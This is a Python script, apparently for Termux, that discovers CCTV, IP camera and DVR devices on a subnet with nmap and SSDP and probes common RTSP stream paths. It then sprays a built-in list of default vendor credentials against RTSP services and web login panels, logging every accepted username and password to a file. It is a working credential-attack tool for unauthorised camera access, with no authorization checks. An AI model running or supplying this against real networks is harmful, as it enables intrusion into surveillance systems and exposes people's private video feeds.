#!/usr/bin/env python3
"""
d9.py — single-file CCTV / IP camera / DVR recon toolkit for termux.

usage:
    python3 d9.py 192.168.1.0/24
    python3 d9.py 192.168.1.0/24 --spray

deps (termux):
    pkg install nmap python ffmpeg
"""

import sys, os, re, json, socket, base64, subprocess, datetime
import urllib.request, urllib.error

# ---------------------------------------------------------------- config

RTSP_PATHS = [
    "/", "/live", "/live/ch0", "/live/ch1", "/live/0/0",
    "/ch01.264", "/h264", "/stream1", "/stream2", "/1/1",
    "/cam/realmonitor?channel=1&subtype=0",
    "/cam/realmonitor?channel=1&subtype=1",
    "/videoMain", "/videoSub",
    "/Streaming/Channels/101", "/Streaming/Channels/102",
    "/Streaming/Channels/201",
    "/h264/ch1/main/av_stream", "/h264/ch1/sub/av_stream",
    "/ISAPI/Streaming/channels/101",
]

PORTS_NMAP = "80,443,554,8000,8080,8081,8443,3702,37777,5000,88"
WEB_PORTS  = [80, 443, 8000, 8080, 8081, 8443, 37777, 5000]

SIGS = {
    "Hikvision": [b"Hikvision", b"hikvision", b"webs"],
    "Dahua":     [b"Dahua", b"dahua", b"WebService"],
    "CP Plus":   [b"CP Plus", b"CPPLUS", b"cpplus"],
    "Reolink":   [b"Reolink", b"reolink"],
    "Xiongmai":  [b"Xiongmai", b"xmeye", b"Sofia"],
    "TP-Link":   [b"TP-LINK", b"tp-link"],
    "ONVIF":     [b"onvif", b"ONVIF"],
    "Axis":      [b"AXIS", b"axis"],
    "Hanwha":    [b"Wisenet", b"Hanwha"],
}

CREDS = [
    ("admin", ""), ("admin", "admin"), ("admin", "12345"),
    ("admin", "123456"), ("admin", "password"), ("admin", "888888"),
    ("admin", "666666"), ("admin", "111111"), ("admin", "1234"),
    ("admin", "root"), ("root", "root"), ("root", "12345"),
    ("root", "password"), ("root", ""), ("user", "user"), ("guest", ""),
    ("admin", "Admin123"), ("admin", "admin123"), ("admin", "hikvision"),
    ("admin", "dahua"), ("admin", "12345678"), ("admin", "12345a"),
]

# ---------------------------------------------------------------- helpers

def log(msg):
    print(msg, flush=True)

def have_nmap():
    return subprocess.call(["which", "nmap"],
                           stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL) == 0

def nmap_sweep(subnet, outdir):
    nmap_txt = os.path.join(outdir, "nmap.txt")
    log(f"[*] nmap sweep on {subnet} ...")
    rc = subprocess.call([
        "nmap", "-Pn", "-sV", "-p", PORTS_NMAP, "--open",
        subnet, "-oN", nmap_txt
    ])
    if rc != 0:
        log("[!] nmap failed")
        return []
    hosts = []
    with open(nmap_txt) as f:
        for line in f:
            m = re.match(r"Nmap scan report for (.+)", line)
            if m:
                token = m.group(1).strip()
                ip = token.split("(")[-1].rstrip(")")
                if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                    if ip not in hosts:
                        hosts.append(ip)
    log(f"[+] {len(hosts)} live hosts")
    return hosts

def ssdp_discover(timeout=3):
    msg = (
        "M-SEARCH * HTTP/1.1\r\n"
        "HOST: 239.255.255.250:1900\r\n"
        "MAN: \"ssdp:discover\"\r\n"
        "MX: 2\r\n"
        "ST: urn:schemas-upnp-org:device:Basic:1\r\n"
        "\r\n"
    ).encode()
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    s.settimeout(timeout)
    try:
        s.sendto(msg, ("239.255.255.250", 1900))
        seen = set()
        while True:
            data, addr = s.recvfrom(1024)
            seen.add(addr[0])
    except socket.timeout:
        pass
    finally:
        s.close()
    return list(seen) if 'seen' in dir() else []

def onvif_discover(hosts):
    extra = ssdp_discover()
    merged = list(dict.fromkeys(list(hosts) + extra))
    log(f"[+] ONVIF/SSDP: {len(merged)} devices total")
    return merged

def rtsp_probe_host(ip):
    """returns list of dicts: {port,path,status,auth}"""
    found = []
    for port in (554, 8554):
        for path in RTSP_PATHS:
            status = rtsp_describe(ip, port, path)
            if status and "401" not in status:
                found.append({"ip": ip, "port": port, "path": path,
                              "status": status, "auth": "none"})
                log(f"[+] {ip}:{port}{path} -> {status}")
                break
        else:
            for u, p in CREDS:
                status = rtsp_describe(ip, port, "/", u, p)
                if status and "401" not in status:
                    found.append({"ip": ip, "port": port, "path": "/",
                                  "status": status, "auth": f"{u}:{p}"})
                    log(f"[+] {ip}:{port}/ auth={u}:{p} -> {status}")
                    break
    return found

def rtsp_describe(ip, port, path, user=None, pw=None, timeout=3):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.settimeout(timeout)
        auth_hdr = ""
        if user is not None:
            raw = f"{user}:{pw}".encode()
            auth_hdr = "Authorization: Basic " + base64.b64encode(raw).decode() + "\r\n"
        req = (f"DESCRIBE rtsp://{ip}:{port}{path} RTSP/1.0\r\n"
               f"CSeq: 1\r\n"
               f"{auth_hdr}"
               f"User-Agent: d9-toolkit\r\n\r\n")
        s.sendall(req.encode())
        data = s.recv(1024).decode(errors="ignore")
        s.close()
        return data.splitlines()[0] if data else None
    except Exception:
        return None

def fetch(url, timeout=5, user=None, pw=None):
    req = urllib.request.Request(url,
        headers={"User-Agent": "Mozilla/5.0 d9-toolkit"})
    if user is not None:
        raw = f"{user}:{pw}".encode()
        req.add_header("Authorization",
                       "Basic " + base64.b64encode(raw).decode())
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4096), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(2048), dict(e.headers)
    except Exception as e:
        return None, str(e).encode(), {}

def identify(body):
    for name, sigs in SIGS.items():
        if any(s in body for s in sigs):
            return name
    return "unknown"

def web_fingerprint_host(ip, spray=False, creds_out=None):
    results = []
    for port in WEB_PORTS:
        for scheme in ("http", "https"):
            url = f"{scheme}://{ip}:{port}/"
            code, body, headers = fetch(url)
            if code is None:
                continue
            dev = identify(body)
            title = ""
            m = re.search(rb"<title>(.*?)</title>", body, re.I | re.S)
            if m:
                title = m.group(1).decode(errors="ignore").strip()[:80]
            entry = {"ip": ip, "port": port, "scheme": scheme,
                     "status": code, "device": dev, "title": title,
                     "server": headers.get("Server", "")}
            results.append(entry)
            log(f"[+] {scheme}://{ip}:{port}/ {code} dev={dev} title={title!r}")

            if spray:
                for u, p in CREDS:
                    c2, _, _ = fetch(url, user=u, pw=p)
                    if c2 == 200:
                        log(f"    [!] {ip}:{port} -> {u}:{p} accepted")
                        if creds_out:
                            with open(creds_out, "a") as f:
                                f.write(f"{ip}:{port} {u}:{p}\n")
                        break
            break
    return results

# ---------------------------------------------------------------- main

def main():
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    subnet = sys.argv[1]
    spray = "--spray" in sys.argv

    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    outdir = f"recon_{ts}"
    os.makedirs(outdir, exist_ok=True)
    log(f"[*] output: {outdir}/")

    # 1. nmap
    if have_nmap():
        hosts = nmap_sweep(subnet, outdir)
    else:
        log("[!] nmap not installed — install with: pkg install nmap")
        hosts = []
    if not hosts:
        log("[!] no live hosts — abort")
        return

    # 2. ONVIF
    devices = onvif_discover(hosts)
    with open(os.path.join(outdir, "onvif.json"), "w") as f:
        json.dump(devices, f, indent=2)

    # 3. RTSP
    log("[*] RTSP probing...")
    rtsp_all = []
    for ip in devices:
        rtsp_all.extend(rtsp_probe_host(ip))
    with open(os.path.join(outdir, "rtsp.json"), "w") as f:
        json.dump(rtsp_all, f, indent=2)
    log(f"[+] RTSP: {len(rtsp_all)} reachable")

    # 4. web panels
    log("[*] web fingerprint...")
    creds_out = os.path.join(outdir, "creds_found.txt")
    web_all = []
    for ip in devices:
        web_all.extend(web_fingerprint_host(ip, spray=spray,
                                            creds_out=creds_out))
    with open(os.path.join(outdir, "web.json"), "w") as f:
        json.dump(web_all, f, indent=2)
    log(f"[+] web: {len(web_all)} panels")

    # summary
    log(f"\n[done] {outdir}/")
    log(f"  hosts:   {len(hosts)}")
    log(f"  rtsp:    {len(rtsp_all)}")
    log(f"  panels:  {len(web_all)}")
    if os.path.exists(creds_out):
        log(f"  creds:   see {creds_out}")

if __name__ == "__main__":
    main()
